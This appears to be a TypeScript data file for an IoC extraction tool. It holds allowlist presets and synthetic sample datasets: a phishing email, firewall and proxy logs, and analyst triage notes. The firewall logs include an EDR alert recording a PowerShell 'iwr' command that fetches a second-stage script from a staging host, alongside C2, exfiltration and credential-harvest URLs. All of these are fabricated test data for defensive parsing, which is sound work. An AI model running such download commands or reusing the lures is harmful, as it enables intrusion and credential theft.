import type { SampleDataset } from '../types/ioc';

export const DEFAULT_ALLOWLIST: string[] = [
  'w3.org',
  'schemas.microsoft.com',
  'protection.outlook.com',
  'mx.google.com',
  'cloudflare.com',
];

export const ALLOWLIST_PRESETS: Array<{ name: string; description: string; entries: string[] }> = [
  {
    name: 'Email Relay & Auth Infrastructure',
    description: 'Common legitimate mail gateways and SPF/DKIM infrastructure seen in email headers.',
    entries: [
      'protection.outlook.com',
      'mx.google.com',
      'mail.protection.outlook.com',
      'amazonses.com',
      'sendgrid.net',
    ],
  },
  {
    name: 'XML / Document Namespaces',
    description: 'Standard schema domains frequently embedded inside Office documents and MIME bodies.',
    entries: [
      'w3.org',
      'schemas.microsoft.com',
      'schemas.openxmlformats.org',
      'purl.org',
    ],
  },
  {
    name: 'Public DNS Resolvers',
    description: 'Common public recursive DNS resolver IP addresses.',
    entries: ['8.8.8.8', '8.8.4.4', '1.1.1.1', '9.9.9.9'],
  },
];

// All samples strictly use RFC-5737 documentation IPs (192.0.2.x, 198.51.100.x, 203.0.113.x),
// RFC-2606 .example domains, and synthetic hashes so no live infrastructure is referenced.
export const SAMPLE_DATASETS: SampleDataset[] = [
  {
    id: 'phishing-email',
    title: 'Suspicious Phishing Email Headers & Body',
    sourceType: 'EML Header + MIME Excerpt',
    summary: 'Raw SMTP received chain, spoofed sender, credential harvest URLs, and attachment hashes.',
    content: `Return-Path: <bounce-9941@mail-dispatch.billing-portal.example>
Delivered-To: finance-ap@corp-internal.example
Received: from mail-out04.billing-portal.example (mail-out04.billing-portal.example [198.51.100.42])
        by mx01.protection.outlook.com with ESMTPS id 4f9a21bc09
        for <finance-ap@corp-internal.example>; Tue, 04 Dec 2026 14:22:18 +0000
Received: from [10.42.18.9] (helo=DESKTOP-8F2K91)
        by mail-out04.billing-portal.example with ESMTPA (198.51.100.42)
        id 1sK9Lm-0004aB-2c; Tue, 04 Dec 2026 14:22:14 +0000
X-Originating-IP: [203.0.113.77]
Authentication-Results: mx01.protection.outlook.com; spf=fail smtp.mailfrom=mail-dispatch.billing-portal.example
From: "Accounts Payable Notice" <invoices@billing-portal.example>
Reply-To: settlement-desk@verify-remittance.example
Subject: URGENT: Overdue Wire Remittance #INV-88412
MIME-Version: 1.0
X-Schema: http://schemas.microsoft.com/office/2004/12/omml

Body excerpt:
Please review the revised wire statement immediately at:
https://auth-sso.verify-remittance.example/portal/login?ref=88412&tenant=corp
Mirror download: http://198.51.100.42:8443/stage/Remittance_88412.zip

Attachment metadata (sandbox detonation):
Filename: Remittance_88412.pdf.lnk
MD5: 44d88612fea8a8f36de82e1278abb02f
SHA1: 2fd4e1c67a2d28fced849ee1bb76e7391b93eb12
SHA256: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
Secondary payload callback: hxxps://cdn-telemetry[.]verify-remittance[.]example/beacon/v2
Duplicate indicator check: 198[.]51[.]100[.]42 and https://auth-sso.verify-remittance.example/portal/login?ref=88412&tenant=corp`,
  },
  {
    id: 'firewall-logs',
    title: 'Firewall & Proxy Egress Logs',
    sourceType: 'Syslog / Proxy CEF',
    summary: 'Mixed internal RFC1918 source hosts contacting external C2 IPs, IPv6 relays, and staging URLs.',
    content: `2026-12-04T15:01:12Z fw-edge-01 ALLOW TCP src=192.168.14.88 dst=203.0.113.19 dpt=443 sni=updates.cloud-sync-api.example bytes=14820
2026-12-04T15:01:15Z fw-edge-01 ALLOW TCP src=192.168.14.88 dst=203.0.113.19 dpt=443 sni=updates.cloud-sync-api.example bytes=94210
2026-12-04T15:01:28Z proxy-02 BLOCK GET http://cdn01.drop-staging.example/bin/agent_x64.dll src=10.12.4.51 dst=198.51.100.104 sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
2026-12-04T15:02:04Z dns-rec-01 QUERY src=172.16.8.22 qname=ns1.fastflux-node.example answer=192.0.2.55
2026-12-04T15:02:05Z dns-rec-01 QUERY src=172.16.8.22 qname=ns1.fastflux-node.example answer=2001:db8:85a3::8a2e:370:7334
2026-12-04T15:03:19Z edr-sensor-09 ALERT host=WKSTN-FIN-04 proc=powershell.exe cmd="iwr https://cdn01.drop-staging.example/ps/stage2.ps1" hash_md5=d41d8cd98f00b204e9800998ecf8427e
2026-12-04T15:04:41Z fw-edge-01 DENY TCP src=192.168.14.88 dst=192.0.2.55 dpt=8080 msg="C2 Beacon Pattern"
2026-12-04T15:05:00Z fw-edge-01 ALLOW UDP src=10.12.4.51 dst=8.8.8.8 dpt=53 bytes=64`,
  },
  {
    id: 'triage-notes',
    title: 'Incident Triage Scratchpad (Mixed Fanged & Defanged)',
    sourceType: 'Analyst Case Notes',
    summary: 'Unstructured SOC shift-handoff notes mixing live URLs, bracketed indicators, and file hashes.',
    content: `IR Case #2026-1184 — Shift Handoff Notes (Analyst: M. Chen)

Initial vector appears to be a macro-enabled spreadsheet downloaded from https://docs-share.external-audit.example/q4/Budget_Review.xlsm.
Earlier shift noted the same domain in defanged form: hxxps://docs-share[.]external-audit[.]example/q4/Budget_Review.xlsm

Observed C2 infrastructure:
- Primary C2: 203.0.113.211 (also logged as 203[.]0[.]113[.]211 in Slack thread)
- Fallback IP: 198.51.100.89 (port 8443)
- Exfil endpoint: https://upload.telemetry-mirror.example/api/v1/ingest
- Threat actor contact email found in ransom note: recovery-ops[@]proton-mirror[.]example

Malicious binaries captured from C:\\ProgramData\\SysCache\\:
1. svchost_helper.exe (SHA-256): a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90
2. updater.dll (SHA-1): 356a192b7913b04c54574d18c28d46e6395428ab
3. config.dat (MD5): 5d41402abc4b2a76b9719d911017c592

Benign hosts checked during triage (ignore internal): 127.0.0.1, 10.0.0.15, and w3.org namespace references.
Next step: block 203.0.113.211 and telemetry-mirror.example on edge firewall and share defanged IoC table in Jira.`,
  },
];
